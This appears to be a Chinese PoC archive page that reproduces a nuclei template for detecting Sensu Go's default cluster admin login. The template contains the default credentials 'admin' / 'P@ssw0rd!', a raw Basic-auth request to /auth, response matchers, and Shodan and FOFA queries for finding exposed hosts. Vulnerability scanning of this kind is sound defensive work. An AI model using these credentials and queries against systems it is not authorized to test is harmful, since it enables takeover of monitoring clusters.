---
title: 'sensu-go-default-login: Sensu Go - Default Login'
cve: ''
severity: 高危
type: ''
vendor: sensu
product: sensu_go
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sensu/sensu-go-default-login.yaml
biupoc_url: https://poc.biu.life/ti/mgrI52U7yhs5E-XwM052aaW-M_67uMJPbEheh5XkJuCCVk3GOcaSHPTJNZ9OjGPo5CS3T6Ih7gxKBw5XD_-z
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sensu/sensu-go-default-login.yaml
---

# sensu-go-default-login: Sensu Go - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mgrI52U7yhs5E-XwM052aaW-M_67uMJPbEheh5XkJuCCVk3GOcaSHPTJNZ9OjGPo5CS3T6Ih7gxKBw5XD_-z) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：sensu_go
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

Sensu Go contains a default login caused by the backend seeding the cluster admin account admin with the password P@ssw0rd! when SENSU_BACKEND_CLUSTER_ADMIN_USERNAME and SENSU_BACKEND_CLUSTER_ADMIN_PASSWORD are not set, letting remote attackers obtain an admin session and control the whole monitoring cluster.

## PoC

```yaml
id: sensu-go-default-login

info:
  name: Sensu Go - Default Login
  author: s4e-io
  severity: high
  description: |
    Sensu Go contains a default login caused by the backend seeding the cluster admin account admin with the password P@ssw0rd! when SENSU_BACKEND_CLUSTER_ADMIN_USERNAME and SENSU_BACKEND_CLUSTER_ADMIN_PASSWORD are not set, letting remote attackers obtain an admin session and control the whole monitoring cluster.
  reference:
    - https://docs.sensu.io/sensu-go/latest/operations/deploy-sensu/install-sensu/
    - https://docs.sensu.io/sensu-go/latest/operations/control-access/create-read-only-user/
    - https://hub.docker.com/r/sensu/sensu
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    verified: true
    max-request: 1
    vendor: sensu
    product: sensu_go
    shodan-query: http.favicon.hash:-749942143
    fofa-query: icon_hash="-749942143" || body="Sensu"
  tags: sensu,sensu-go,default-login

variables:
  username: "admin"
  password: "P@ssw0rd!"

http:
  - raw:
      - |
        GET /auth HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    host-redirects: true
    max-redirects: 2

    matchers:
      - type: dsl
        dsl:
          - 'regex("\"access_token\"\\s*:\\s*\"eyJ", body)'
          - 'contains_all(body, "\"refresh_token\"", "\"expires_at\"")'
          - 'contains(content_type, "json")'
          - 'status_code == 200'
        condition: and
# digest: 490a004630440220156ef72e2d01ab667943e133aa83da1e18f9d8ec4caa7ad2304ad3fa20999a0a022051b8c1eb85386feb406e198467116bc19794e968493f6c0d3833d6fe69113956:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_sensu-go-default-login-sensu-go-default-login.yaml`](../../pocs/2026/2026_sensu-go-default-login-sensu-go-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/sensu/sensu-go-default-login.yaml
